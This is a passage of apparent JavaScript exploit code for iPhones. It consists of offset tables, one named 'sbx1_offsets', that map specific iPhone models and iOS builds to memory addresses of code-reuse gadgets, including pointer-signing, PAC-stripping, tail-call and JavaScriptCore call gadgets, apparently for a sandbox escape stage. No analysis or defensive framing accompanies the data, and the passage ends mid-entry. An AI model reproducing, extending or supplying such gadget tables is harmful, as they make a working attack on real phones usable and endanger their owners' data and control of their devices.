   "iPhone17,1_22E252": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eb112ecn,
      tcall_X0LG: 0x21eda5f24n,
      tcall_RLG: 0x20db52218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x261ee098cn,
      fcall_14_args_write_x8: 0x24c76cf7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a7aefd4n,
      transformSurface_gadget: 0x20ff38970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone17,2_22E252": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eb112ecn,
      tcall_X0LG: 0x21eda5f24n,
      tcall_RLG: 0x20db52218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x261ee098cn,
      fcall_14_args_write_x8: 0x24c76cf7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a7aefd4n,
      transformSurface_gadget: 0x20ff38970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone17,3_22E252": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eb0d2ecn,
      tcall_X0LG: 0x21eda1f24n,
      tcall_RLG: 0x20db4e218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x261b3198cn,
      fcall_14_args_write_x8: 0x24c768f7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a7aafd4n,
      transformSurface_gadget: 0x20ff34970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone17,4_22E252": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eb0d2ecn,
      tcall_X0LG: 0x21eda1f24n,
      tcall_RLG: 0x20db4e218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x261b3198cn,
      fcall_14_args_write_x8: 0x24c768f7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a7aafd4n,
      transformSurface_gadget: 0x20ff34970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone17,5_22E252": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eb052ecn,
      tcall_X0LG: 0x21ed99f24n,
      tcall_RLG: 0x20db46218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x26189b98cn,
      fcall_14_args_write_x8: 0x24c760f7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a7a2fd4n,
      transformSurface_gadget: 0x20ff2c970n,
      xpac_gadget: 0x1b63da15cn
   }
};

    sbx1_offsets = {
   "iPhone11,2_4_6_22F76": {
      malloc_restore_2_gadget: 0x1a9a3b6c8n,
      dyld_signPointer_gadget: 0x1a9a6d0a4n,
      malloc_restore_0_gadget: 0x18fdaf28cn,
      malloc_restore_1_gadget: 0x1caa9d5c8n,
      malloc_restore_3_gadget: 0x19033cd18n,
      self_loop: 0x1900efd38n,
      tcall_CRLG: 0x23f2f82ecn,
      tcall_X0LG: 0x21f256150n,
      tcall_RLG: 0x20dfb6178n,
      tcall_CSSG: 0x1ad86ac3cn,
      tcall_DSSG: 0x1a9fb7b10n,
      tcall_DG: 0x1e06543f8n,
      _CFObjectCopyProperty: 0x18e5b6554n,
      load_x1x3x8: 0x2612ca98cn,
      fcall_14_args_write_x8: 0x24cbe4054n,
      _4_fcalls: 0x1c6688bf8n,
      jsvm_isNAN_fcall_gadget: 0x19ecaca60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9a0n,
      store_x0_x0: 0x19434f3f4n,
      mov_x0_x22: 0x19415286cn,
      str_x1_x2: 0x1e6ce5b00n,
      add_x22_0x90: 0x23af8a02cn,
      transformSurface_gadget: 0x2103d4b70n,
      xpac_gadget: 0x1b6838a08n
   },
   "iPhone11,8_22F76": {
      malloc_restore_2_gadget: 0x1a9a3b6c8n,
      dyld_signPointer_gadget: 0x1a9a6d0a4n,
      malloc_restore_0_gadget: 0x18fdaf28cn,
      malloc_restore_1_gadget: 0x1caa9d5c8n,
      malloc_restore_3_gadget: 0x19033cd18n,
      self_loop: 0x1900efd38n,
      tcall_CRLG: 0x23f2c42ecn,
      tcall_X0LG: 0x21f256150n,
      tcall_RLG: 0x20dfb6178n,
      tcall_CSSG: 0x1ad86ac3cn,
      tcall_DSSG: 0x1a9fb7b10n,
      tcall_DG: 0x1e06543f8n,
      _CFObjectCopyProperty: 0x18e5b6554n,
      load_x1x3x8: 0x2612bd98cn,
      fcall_14_args_write_x8: 0x24cbb0054n,
      _4_fcalls: 0x1c6688bf8n,
      jsvm_isNAN_fcall_gadget: 0x19ecaca60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9a0n,
      store_x0_x0: 0x19434f3f4n,
      mov_x0_x22: 0x19415286cn,
      str_x1_x2: 0x1e6ce5b00n,
      add_x22_0x90: 0x23af5602cn,
      transformSurface_gadget: 0x2103d4b70n,
      xpac_gadget: 0x1b6838a08n
   },
   "iPhone12,1_22F76": {
      malloc_restore_2_gadget: 0x1a9a3b6c8n,
      dyld_signPointer_gadget: 0x1a9a6d0a4n,
      malloc_restore_0_gadget: 0x18fdaf28cn,
      malloc_restore_1_gadget: 0x1caa9d5c8n,
      malloc_restore_3_gadget: 0x19033cd18n,
      self_loop: 0x1900efd38n,
      tcall_CRLG: 0x23f2c42ecn,
      tcall_X0LG: 0x21f256150n,
      tcall_RLG: 0x20dfb6178n,
      tcall_CSSG: 0x1ad86ac3cn,
      tcall_DSSG: 0x1a9fb7b10n,
      tcall_DG: 0x1e06543f8n,
      _CFObjectCopyProperty: 0x18e5b6554n,
      load_x1x3x8: 0x2613ab98cn,
      fcall_14_args_write_x8: 0x24cbf8054n,
      _4_fcalls: 0x1c6688bf8n,
      jsvm_isNAN_fcall_gadget: 0x19ecaca60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9a0n,
      store_x0_x0: 0x19434f3f4n,
      mov_x0_x22: 0x19415286cn,
      str_x1_x2: 0x1e6ce5b00n,
      add_x22_0x90: 0x23af5602cn,
      transformSurface_gadget: 0x2103d4b70n,
      xpac_gadget: 0x1b6838a08n
   },
   "iPhone12,3_5_22F76": {
      malloc_restore_2_gadget: 0x1a9a3b6c8n,
      dyld_signPointer_gadget: 0x1a9a6d0a4n,
      malloc_restore_0_gadget: 0x18fdaf28cn,
      malloc_restore_1_gadget: 0x1caa9d5c8n,
      malloc_restore_3_gadget: 0x19033cd18n,
      self_loop: 0x1900efd38n,
      tcall_CRLG: 0x23f2c42ecn,
      tcall_X0LG: 0x21f256150n,
      tcall_RLG: 0x20dfb6178n,
      tcall_CSSG: 0x1ad86ac3cn,
      tcall_DSSG: 0x1a9fb7b10n,
      tcall_DG: 0x1e06543f8n,
      _CFObjectCopyProperty: 0x18e5b6554n,
      load_x1x3x8: 0x2613ab98cn,
      fcall_14_args_write_x8: 0x24cbf8054n,
      _4_fcalls: 0x1c6688bf8n,
      jsvm_isNAN_fcall_gadget: 0x19ecaca60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9a0n,
      store_x0_x0: 0x19434f3f4n,
      mov_x0_x22: 0x19415286cn,
      str_x1_x2: 0x1e6ce5b00n,
      add_x22_0x90: 0x23af5602cn,
      transformSurface_gadget: 0x2103d4b70n,
      xpac_gadget: 0x1b6838a08n
   },
   "iPhone12,8_22F76": {
      malloc_restore_2_gadget: 0x1a9a3b6c8n,
      dyld_signPointer_gadget: 0x1a9a6d0a4n,
      malloc_restore_0_gadget: 0x18fdaf28cn,
      malloc_restore_1_gadget: 0x1caa9d5c8n,
      malloc_restore_3_gadget: 0x19033cd18n,
      self_loop: 0x1900efd38n,
      tcall_CRLG: 0x23f1d42ecn,
      tcall_X0LG: 0x21f24a150n,
      tcall_RLG: 0x20dfaa178n,
      tcall_CSSG: 0x1ad86ac3cn,
      tcall_DSSG: 0x1a9fb7b10n,
      tcall_DG: 0x1e06543f8n,
      _CFObjectCopyProperty: 0x18e5b6554n,
      load_x1x3x8: 0x2612e298cn,
      fcall_14_args_write_x8: 0x24cb00054n,
      _4_fcalls: 0x1c6688bf8n,
      jsvm_isNAN_fcall_gadget: 0x19ecaca60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9a0n,
      store_x0_x0: 0x19434f3f4n,
      mov_x0_x22: 0x19415286cn,
      str_x1_x2: 0x1e6ce5b00n,
      add_x22_0x90: 0x23ae6802cn,
      transformSurface_gadget: 0x2103c8b70n,
      xpac_gadget: 0x1b6838a08n
   },
   "iPhone13,1_22F76": {
      malloc_restore_2_gadget: 0x1a9a3b6c8n,
      dyld_signPointer_gadget: 0x1a9a6d0a4n,
      malloc_restore_0_gadget: 0x18fdaf28cn,
      malloc_restore_1_gadget: 0x1caa9d5c8n,
      malloc_restore_3_gadget: 0x19033cd18n,
      self_loop: 0x1900efd38n,
      tcall_CRLG: 0x23f0fe2ecn,
      tcall_X0LG: 0x21f26d150n,
      tcall_RLG: 0x20dfba178n,
      tcall_CSSG: 0x1ad86ac3cn,
      tcall_DSSG: 0x1a9fb7b10n,
      tcall_DG: 0x1e06543f8n,
      _CFObjectCopyProperty: 0x18e5b6554n,
      load_x1x3x8: 0x26164e98cn,
      fcall_14_args_write_x8: 0x24cdcf054n,
      _4_fcalls: 0x1c6688bf8n,
      jsvm_isNAN_fcall_gadget: 0x19ecaca60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9a0n,
      store_x0_x0: 0x19434f3f4n,
      mov_x0_x22: 0x19415286cn,
      str_x1_x2: 0x1e6ce5b00n,
      add_x22_0x90: 0x23ad9502cn,
      transformSurface_gadget: 0x2103d8b70n,
      xpac_gadget: 0x1b6838a08n
   },
   "iPhone13,2_3_22F76": {
      malloc_restore_2_gadget: 0x1a9a3b6c8n,
      dyld_signPointer_gadget: 0x1a9a6d0a4n,
      malloc_restore_0_gadget: 0x18fdaf28cn,
      malloc_restore_1_gadget: 0x1caa9d5c8n,
      malloc_restore_3_gadget: 0x19033cd18n,
      self_loop: 0x1900efd38n,
      tcall_CRLG: 0x23f1022ecn,
      tcall_X0LG: 0x21f271150n,
      tcall_RLG: 0x20dfbe178n,
      tcall_CSSG: 0x1ad86ac3cn,
      tcall_DSSG: 0x1a9fb7b10n,
      tcall_DG: 0x1e06543f8n,
      _CFObjectCopyProperty: 0x18e5b6554n,
      load_x1x3x8: 0x2619ec98cn,
      fcall_14_args_write_x8: 0x24cdd3054n,
      _4_fcalls: 0x1c6688bf8n,
      jsvm_isNAN_fcall_gadget: 0x19ecaca60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9a0n,
      store_x0_x0: 0x19434f3f4n,
      mov_x0_x22: 0x19415286cn,
      str_x1_x2: 0x1e6ce5b00n,
      add_x22_0x90: 0x23ad9902cn,
      transformSurface_gadget: 0x2103dcb70n,
      xpac_gadget: 0x1b6838a08n
   },
   "iPhone13,4_22F76": {
      malloc_restore_2_gadget: 0x1a9a3b6c8n,
      dyld_signPointer_gadget: 0x1a9a6d0a4n,
      malloc_restore_0_gadget: 0x18fdaf28cn,
      malloc_restore_1_gadget: 0x1caa9d5c8n,
      malloc_restore_3_gadget: 0x19033cd18n,
      self_loop: 0x1900efd38n,
      tcall_CRLG: 0x23f1022ecn,
      tcall_X0LG: 0x21f271150n,
      tcall_RLG: 0x20dfbe178n,
      tcall_CSSG: 0x1ad86ac3cn,
      tcall_DSSG: 0x1a9fb7b10n,
      tcall_DG: 0x1e06543f8n,
      _CFObjectCopyProperty: 0x18e5b6554n,
      load_x1x3x8: 0x2619ec98cn,
      fcall_14_args_write_x8: 0x24cdd3054n,
      _4_fcalls: 0x1c6688bf8n,
      jsvm_isNAN_fcall_gadget: 0x19ecaca60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9a0n,
      store_x0_x0: 0x19434f3f4n,
      mov_x0_x22: 0x19415286cn,
      str_x1_x2: 0x1e6ce5b00n,
      add_x22_0x90: 0x23ad9902cn,
      transformSurface_gadget: 0x2103dcb70n,
      xpac_gadget: 0x1b6838a08n
   },
   "iPhone14,2_22F76": {
      malloc_restore_2_gadget: 0x1a9a3b6c8n,
      dyld_signPointer_gadget: 0x1a9a6d0a4n,
      malloc_restore_0_gadget: 0x18fdaf28cn,
      malloc_restore_1_gadget: 0x1caa9d5c8n,
      malloc_restore_3_gadget: 0x19033cd18n,
      self_loop: 0x1900efd38n,
      tcall_CRLG: 0x23f0ce2ecn,
      tcall_X0LG: 0x21f275150n,
      tcall_RLG: 0x20dfc2178n,
      tcall_CSSG: 0x1ad86ac3cn,
      tcall_DSSG: 0x1a9fb7b10n,
      tcall_DG: 0x1e06543f8n,
      _CFObjectCopyProperty: 0x18e5b6554n,
      load_x1x3x8: 0x261db298cn,
      fcall_14_args_write_x8: 0x24ce17054n,
      _4_fcalls: 0x1c6688bf8n,
      jsvm_isNAN_fcall_gadget: 0x19ecaca60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9a0n,
      store_x0_x0: 0x19434f3f4n,
      mov_x0_x22: 0x19415286cn,
      str_x1_x2: 0x1e6ce5b00n,
      add_x22_0x90: 0x23ad6502cn,
      transformSurface_gadget: 0x2103e0b70n,
      xpac_gadget: 0x1b6838a08n
   },
   "iPhone14,3_22F76": {
      malloc_restore_2_gadget: 0x1a9a3b6c8n,
      dyld_signPointer_gadget: 0x1a9a6d0a4n,
      malloc_restore_0_gadget: 0x18fdaf28cn,
      malloc_restore_1_gadget: 0x1caa9d5c8n,
      malloc_restore_3_gadget: 0x19033cd18n,
      self_loop: 0x1900efd38n,
      tcall_CRLG: 0x23f0ce2ecn,
      tcall_X0LG: 0x21f275150n,
      tcall_RLG: 0x20dfc2178n,
      tcall_CSSG: 0x1ad86ac3cn,
      tcall_DSSG: 0x1a9fb7b10n,
      tcall_DG: 0x1e06543f8n,
      _CFObjectCopyProperty: 0x18e5b6554n,
      load_x1x3x8: 0x261db298cn,
      fcall_14_args_write_x8: 0x24ce17054n,
      _4_fcalls: 0x1c6688bf8n,
      jsvm_isNAN_fcall_gadget: 0x19ecaca60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9a0n,
      store_x0_x0: 0x19434f3f4n,
      mov_x0_x22: 0x19415286cn,
      str_x1_x2: 0x1e6ce5b00n,
      add_x22_0x90: 0x23ad6502cn,
      transformSurface_gadget: 0x2103e0b70n,
      xpac_gadget: 0x1b6838a08n
   },
   "iPhone14,4_22F76": {
      malloc_restore_2_gadget: 0x1a9a3b6c8n,
      dyld_signPointer_gadget: 0x1a9a6d0a4n,
      malloc_restore_0_gadget: 0x18fdaf28cn,
      malloc_restore_1_gadget: 0x1caa9d5c8n,
      malloc_restore_3_gadget: 0x19033cd18n,
      self_loop: 0x1900efd38n,
      tcall_CRLG: 0x23f0ca2ecn,
      tcall_X0LG: 0x21f271150n,
      tcall_RLG: 0x20dfbe178n,
      tcall_CSSG: 0x1ad86ac3cn,
      tcall_DSSG: 0x1a9fb7b10n,
      tcall_DG: 0x1e06543f8n,
      _CFObjectCopyProperty: 0x18e5b6554n,
      load_x1x3x8: 0x261a1498cn,
      fcall_14_args_write_x8: 0x24ce13054n,
      _4_fcalls: 0x1c6688bf8n,
      jsvm_isNAN_fcall_gadget: 0x19ecaca60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9a0n,
      store_x0_x0: 0x19434f3f4n,
      mov_x0_x22: 0x19415286cn,
      str_x1_x2: 0x1e6ce5b00n,
      add_x22_0x90: 0x23ad6102cn,
      transformSurface_gadget: 0x2103dcb70n,
      xpac_gadget: 0x1b6838a08n
   },
   "iPhone14,5_22F76": {
      malloc_restore_2_gadget: 0x1a9a3b6c8n,
      dyld_signPointer_gadget: 0x1a9a6d0a4n,
      malloc_restore_0_gadget: 0x18fdaf28cn,
      malloc_restore_1_gadget: 0x1caa9d5c8n,
      malloc_restore_3_gadget: 0x19033cd18n,
      self_loop: 0x1900efd38n,
      tcall_CRLG: 0x23f0ca2ecn,
      tcall_X0LG: 0x21f271150n,
      tcall_RLG: 0x20dfbe178n,
      tcall_CSSG: 0x1ad86ac3cn,
      tcall_DSSG: 0x1a9fb7b10n,
      tcall_DG: 0x1e06543f8n,
      _CFObjectCopyProperty: 0x18e5b6554n,
      load_x1x3x8: 0x261a1498cn,
      fcall_14_args_write_x8: 0x24ce13054n,
      _4_fcalls: 0x1c6688bf8n,
      jsvm_isNAN_fcall_gadget: 0x19ecaca60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9a0n,
      store_x0_x0: 0x19434f3f4n,
      mov_x0_x22: 0x19415286cn,
      str_x1_x2: 0x1e6ce5b00n,
      add_x22_0x90: 0x23ad6102cn,
      transformSurface_gadget: 0x2103dcb70n,
      xpac_gadget: 0x1b6838a08n
   },
   "iPhone14,6_22F76": {
      malloc_restore_2_gadget: 0x1a9a3b6c8n,
      dyld_signPointer_gadget: 0x1a9a6d0a4n,
      malloc_restore_0_gadget: 0x18fdaf28cn,
      malloc_restore_1_gadget: 0x1caa9d5c8n,
      malloc_restore_3_gadget: 0x19033cd18n,
      self_loop: 0x1900efd38n,
      tcall_CRLG: 0x23f0362ecn,
      tcall_X0LG: 0x21f261150n,
      tcall_RLG: 0x20dfae178n,
      tcall_CSSG: 0x1ad86ac3cn,
      tcall_DSSG: 0x1a9fb7b10n,
      tcall_DG: 0x1e06543f8n,
      _CFObjectCopyProperty: 0x18e5b6554n,
      load_x1x3x8: 0x2619af98cn,
      fcall_14_args_write_x8: 0x24cd77054n,
      _4_fcalls: 0x1c6688bf8n,
      jsvm_isNAN_fcall_gadget: 0x19ecaca60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9a0n,
      store_x0_x0: 0x19434f3f4n,
      mov_x0_x22: 0x19415286cn,
      str_x1_x2: 0x1e6ce5b00n,
      add_x22_0x90: 0x23accd02cn,
      transformSurface_gadget: 0x2103ccb70n,
      xpac_gadget: 0x1b6838a08n
   },
   "iPhone14,7_22F76": {
      malloc_restore_2_gadget: 0x1a9a3b6c8n,
      dyld_signPointer_gadget: 0x1a9a6d0a4n,
      malloc_restore_0_gadget: 0x18fdaf28cn,
      malloc_restore_1_gadget: 0x1caa9d5c8n,
      malloc_restore_3_gadget: 0x19033cd18n,
      self_loop: 0x1900efd38n,
      tcall_CRLG: 0x23f0da2ecn,
      tcall_X0LG: 0x21f281150n,
      tcall_RLG: 0x20dfce178n,
      tcall_CSSG: 0x1ad86ac3cn,
      tcall_DSSG: 0x1a9fb7b10n,
      tcall_DG: 0x1e06543f8n,
      _CFObjectCopyProperty: 0x18e5b6554n,
      load_x1x3x8: 0x261dcc98cn,
      fcall_14_args_write_x8: 0x24ce23054n,
      _4_fcalls: 0x1c6688bf8n,
      jsvm_isNAN_fcall_gadget: 0x19ecaca60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9a0n,
      store_x0_x0: 0x19434f3f4n,
      mov_x0_x22: 0x19415286cn,
      str_x1_x2: 0x1e6ce5b00n,
      add_x22_0x90: 0x23ad7102cn,
      transformSurface_gadget: 0x2103ecb70n,
      xpac_gadget: 0x1b6838a08n
   },
   "iPhone14,8_22F76": {
      malloc_restore_2_gadget: 0x1a9a3b6c8n,
      dyld_signPointer_gadget: 0x1a9a6d0a4n,
      malloc_restore_0_gadget: 0x18fdaf28cn,
      malloc_restore_1_gadget: 0x1caa9d5c8n,
      malloc_restore_3_gadget: 0x19033cd18n,
      self_loop: 0x1900efd38n,
      tcall_CRLG: 0x23f0da2ecn,
      tcall_X0LG: 0x21f281150n,
      tcall_RLG: 0x20dfce178n,
      tcall_CSSG: 0x1ad86ac3cn,
      tcall_DSSG: 0x1a9fb7b10n,
      tcall_DG: 0x1e06543f8n,
      _CFObjectCopyProperty: 0x18e5b6554n,
      load_x1x3x8: 0x261dcc98cn,
      fcall_14_args_write_x8: 0x24ce23054n,
      _4_fcalls: 0x1c6688bf8n,
      jsvm_isNAN_fcall_gadget: 0x19ecaca60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9a0n,
      store_x0_x0: 0x19434f3f4n,
      mov_x0_x22: 0x19415286cn,
      str_x1_x2: 0x1e6ce5b00n,
      add_x22_0x90: 0x23ad7102cn,
      transformSurface_gadget: 0x2103ecb70n,
      xpac_gadget: 0x1b6838a08n
   },
   "iPhone15,2_22F76": {
      malloc_restore_2_gadget: 0x1a9a3f6c8n,
      dyld_signPointer_gadget: 0x1a9a710a4n,
      malloc_restore_0_gadget: 0x18fdb328cn,
      malloc_restore_1_gadget: 0x1caaa15c8n,
      malloc_restore_3_gadget: 0x190340d18n,
      self_loop: 0x1900f3d38n,
      tcall_CRLG: 0x23f1202ecn,
      tcall_X0LG: 0x21f289150n,
      tcall_RLG: 0x20dfd6178n,
      tcall_CSSG: 0x1ad86ec3cn,
      tcall_DSSG: 0x1a9fbbb10n,
      tcall_DG: 0x1e06583f8n,
      _CFObjectCopyProperty: 0x18e5ba554n,
      load_x1x3x8: 0x2621c198cn,
      fcall_14_args_write_x8: 0x24ce6c054n,
      _4_fcalls: 0x1c668cbf8n,
      jsvm_isNAN_fcall_gadget: 0x19ecb0a60n,
      jsvm_isNAN_fcall_gadget2: 0x1803b29a0n,
      store_x0_x0: 0x1943533f4n,
      mov_x0_x22: 0x19415686cn,
      str_x1_x2: 0x1e6ce9b00n,
      add_x22_0x90: 0x23adb902cn,
      transformSurface_gadget: 0x2103f4b70n,
      xpac_gadget: 0x1b683ca08n
   },
   "iPhone15,3_22F76": {
      malloc_restore_2_gadget: 0x1a9a3f6c8n,
      dyld_signPointer_gadget: 0x1a9a710a4n,
      malloc_restore_0_gadget: 0x18fdb328cn,
      malloc_restore_1_gadget: 0x1caaa15c8n,
      malloc_restore_3_gadget: 0x190340d18n,
      self_loop: 0x1900f3d38n,
      tcall_CRLG: 0x23f1202ecn,
      tcall_X0LG: 0x21f289150n,
      tcall_RLG: 0x20dfd6178n,
      tcall_CSSG: 0x1ad86ec3cn,
      tcall_DSSG: 0x1a9fbbb10n,
      tcall_DG: 0x1e06583f8n,
      _CFObjectCopyProperty: 0x18e5ba554n,
      load_x1x3x8: 0x2621c198cn,
      fcall_14_args_write_x8: 0x24ce6c054n,
      _4_fcalls: 0x1c668cbf8n,
      jsvm_isNAN_fcall_gadget: 0x19ecb0a60n,
      jsvm_isNAN_fcall_gadget2: 0x1803b29a0n,
      store_x0_x0: 0x1943533f4n,
      mov_x0_x22: 0x19415686cn,
      str_x1_x2: 0x1e6ce9b00n,
      add_x22_0x90: 0x23adb902cn,
      transformSurface_gadget: 0x2103f4b70n,
      xpac_gadget: 0x1b683ca08n
   },
   "iPhone15,4_22F76": {
      malloc_restore_2_gadget: 0x1a9a3f6c8n,
      dyld_signPointer_gadget: 0x1a9a710a4n,
      malloc_restore_0_gadget: 0x18fdb328cn,
      malloc_restore_1_gadget: 0x1caaa15c8n,
      malloc_restore_3_gadget: 0x190340d18n,
      self_loop: 0x1900f3d38n,
      tcall_CRLG: 0x23f1202ecn,
      tcall_X0LG: 0x21f289150n,
      tcall_RLG: 0x20dfd6178n,
      tcall_CSSG: 0x1ad86ec3cn,
      tcall_DSSG: 0x1a9fbbb10n,
      tcall_DG: 0x1e06583f8n,
      _CFObjectCopyProperty: 0x18e5ba554n,
      load_x1x3x8: 0x261e6698cn,
      fcall_14_args_write_x8: 0x24ce6c054n,
      _4_fcalls: 0x1c668cbf8n,
      jsvm_isNAN_fcall_gadget: 0x19ecb0a60n,
      jsvm_isNAN_fcall_gadget2: 0x1803b29a0n,
      store_x0_x0: 0x1943533f4n,
      mov_x0_x22: 0x19415686cn,
      str_x1_x2: 0x1e6ce9b00n,
      add_x22_0x90: 0x23adb902cn,
      transformSurface_gadget: 0x2103f4b70n,
      xpac_gadget: 0x1b683ca08n
   },
   "iPhone15,5_22F76": {
      malloc_restore_2_gadget: 0x1a9a3f6c8n,
      dyld_signPointer_gadget: 0x1a9a710a4n,
      malloc_restore_0_gadget: 0x18fdb328cn,
      malloc_restore_1_gadget: 0x1caaa15c8n,
      malloc_restore_3_gadget: 0x190340d18n,
      self_loop: 0x1900f3d38n,
      tcall_CRLG: 0x23f1202ecn,
      tcall_X0LG: 0x21f289150n,
      tcall_RLG: 0x20dfd6178n,
      tcall_CSSG: 0x1ad86ec3cn,
      tcall_DSSG: 0x1a9fbbb10n,
      tcall_DG: 0x1e06583f8n,
      _CFObjectCopyProperty: 0x18e5ba554n,
      load_x1x3x8: 0x261e6698cn,
      fcall_14_args_write_x8: 0x24ce6c054n,
      _4_fcalls: 0x1c668cbf8n,
      jsvm_isNAN_fcall_gadget: 0x19ecb0a60n,
      jsvm_isNAN_fcall_gadget2: 0x1803b29a0n,
      store_x0_x0: 0x1943533f4n,
      mov_x0_x22: 0x19415686cn,
      str_x1_x2: 0x1e6ce9b00n,
      add_x22_0x90: 0x23adb902cn,
      transformSurface_gadget: 0x2103f4b70n,
      xpac_gadget: 0x1b683ca08n
   },
   "iPhone16,1_22F76": {
      malloc_restore_2_gadget: 0x1a9a3f6c8n,
      dyld_signPointer_gadget: 0x1a9a710a4n,
      malloc_restore_0_gadget: 0x18fdb328cn,
      malloc_restore_1_gadget: 0x1caaa15c8n,
      malloc_restore_3_gadget: 0x190340d18n,
      self_loop: 0x1900f3d38n,
      tcall_CRLG: 0x23f1202ecn,
      tcall_X0LG: 0x21f28d150n,
      tcall_RLG: 0x20dfda178n,
      tcall_CSSG: 0x1ad86ec3cn,
      tcall_DSSG: 0x1a9fbbb10n,
      tcall_DG: 0x1e06583f8n,
      _CFObjectCopyProperty: 0x18e5ba554n,
      load_x1x3x8: 0x2629b198cn,
      fcall_14_args_write_x8: 0x24d60b054n,
      _4_fcalls: 0x1c668cbf8n,
      jsvm_isNAN_fcall_gadget: 0x19ecb0a60n,
      jsvm_isNAN_fcall_gadget2: 0x1803b29a0n,
      store_x0_x0: 0x1943533f4n,
      mov_x0_x22: 0x19415686cn,
      str_x1_x2: 0x1e6ce9b00n,
      add_x22_0x90: 0x23adb902cn,
      transformSurface_gadget: 0x2103f8b70n,
      xpac_gadget: 0x1b683ca08n
   },
   "iPhone16,2_22F76": {
      malloc_restore_2_gadget: 0x1a9a3f6c8n,
      dyld_signPointer_gadget: 0x1a9a710a4n,
      malloc_restore_0_gadget: 0x18fdb328cn,
      malloc_restore_1_gadget: 0x1caaa15c8n,
      malloc_restore_3_gadget: 0x190340d18n,
      self_loop: 0x1900f3d38n,
      tcall_CRLG: 0x23f1202ecn,
      tcall_X0LG: 0x21f28d150n,
